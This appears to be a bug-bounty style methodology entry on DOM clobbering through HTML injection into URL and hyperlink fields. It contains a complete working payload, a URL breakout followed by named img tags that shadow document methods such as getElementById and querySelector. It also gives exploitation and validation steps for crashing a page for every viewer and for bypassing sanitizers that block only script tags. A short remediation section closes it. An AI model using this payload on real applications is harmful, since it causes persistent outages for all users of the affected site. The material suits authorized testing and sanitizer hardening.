# Document Object Method Clobbering via Named Elements (Persistent DoS)

## Overview

HTML injection into URL/hyperlink fields injects named `<img>`, `<a>`, `<form>`, or `<embed>` elements whose `name` attributes shadow native `document` methods. When app's JS calls clobbered method (`document.getElementById`, `document.querySelector`), receives `HTMLElement` instead of function → `TypeError`, crashing page permanently for every user loading affected content.

Effective against sanitizers blocking `<script>` but permitting named elements with arbitrary `name`. DoS persistent: each reload re-renders injected markup, re-triggers crash.

**Severity:** P3 — Persistent DoS. No data exfiltration but no user interaction beyond opening content.

---

## Indicators of Vulnerability

- Rich-text editors, post composers, link fields rendering submitted HTML on page load
- URL inputs allowing raw HTML injection by breaking out with `">`
- Sanitizers blocklisting `<script>` but not stripping `name` from `<img>`, `<a>`, `<form>`, `<embed>`
- Named elements survive into live DOM alongside JS calling `document.*` methods

---

## Exploitation

### 1. Identify injection point

URL/hyperlink fields in rich-text editors, post/comment composers, or any field rendered as HTML alongside app JS.

### 2. Break out of URL context

`https://xyz.com">` satisfies URL-format validation while injecting closing `"` and `>` to escape attribute context.

### 3. Named elements → document method shadow

Browser exposes named elements as `document` properties (legacy DOM named-access):

```
document["constructor"]    // normally Function; clobbered → HTMLImageElement
document["getElementById"] // normally function; clobbered → HTMLImageElement
```

Applies to any element with `name` matching: `<img>`, `<a>`, `<form>`, `<embed>`, `<object>`.

### URL Field Injection Payload

```
https://xyz.com"><img src=x name='constructor' /><img src=x name='adoptNode' /><img src=x name='importNode' /><img src=x name='getElementById' /><img src=x name='getElementsByTagName' /><img src=x name='createElementNS' /><img src=x name='createEvent' /><img src=x name='createRange' /><img src=x name='createNodeIterator' /><img src=x name='querySelector' /><img src=x name='normalize' /><img src=x name='valueOf' />
```

Breakdown:
```
https://xyz.com">          # Valid URL prefix; " escapes attribute, > ends tag
<img src=x name='constructor' />          # Clobbers document.constructor
<img src=x name='adoptNode' />            # Clobbers document.adoptNode()
<img src=x name='importNode' />           # Clobbers document.importNode()
<img src=x name='getElementById' />       # Clobbers most-called DOM lookup
<img src=x name='getElementsByTagName' /> # Clobbers tag-name queries
<img src=x name='createElementNS' />      # Clobbers namespace-aware element creation
<img src=x name='createEvent' />          # Clobbers event object creation
<img src=x name='createRange' />          # Clobbers range selection APIs
<img src=x name='createNodeIterator' />   # Clobbers tree-walker APIs
<img src=x name='querySelector' />        # Clobbers CSS selector lookup
<img src=x name='normalize' />            # Clobbers DOM normalization
<img src=x name='valueOf' />              # Clobbers valueOf — affects type coercion
```

### Resulting Runtime Error

```
TypeError: document.getElementById is not a function
TypeError: document.querySelector is not a function
TypeError: document.constructor is not a function
```

Crash halts further script execution. Every reload reproduces because markup persists.

---

## Validation

1. Submit payload in URL/hyperlink field, save
2. Open DevTools console before loading affected page
3. Load page — observe `TypeError: document.X is not a function` immediately
4. Reload — crash recurs without attacker action
5. Open in fresh session (different user) — crash affects all viewers

**Impact:** Persistent availability loss for all users loading affected content. No attacker interaction after submission. Sanitizers blocking only `<script>` fully bypassed.

---

## Key Takeaways

- Named-element DOM access = legacy feature, not bug — browsers intentionally expose `name`-attributed elements as `document` properties. Sanitizers must explicitly deny `name` on non-anchor elements
- `https://xyz.com">` = reliable URL attribute breakout when format validation present but HTML encoding not enforced
- Mass method clobbering (`constructor`, `querySelector`, `getElementById`, `createEvent` simultaneously) ensures crash regardless of execution order
- **Remediation:** Strip `name` from `<img>`, `<a>`, `<form>`, `<embed>` during sanitization; HTML-encode all user-supplied URL values; avoid `document[dynamicName]` patterns
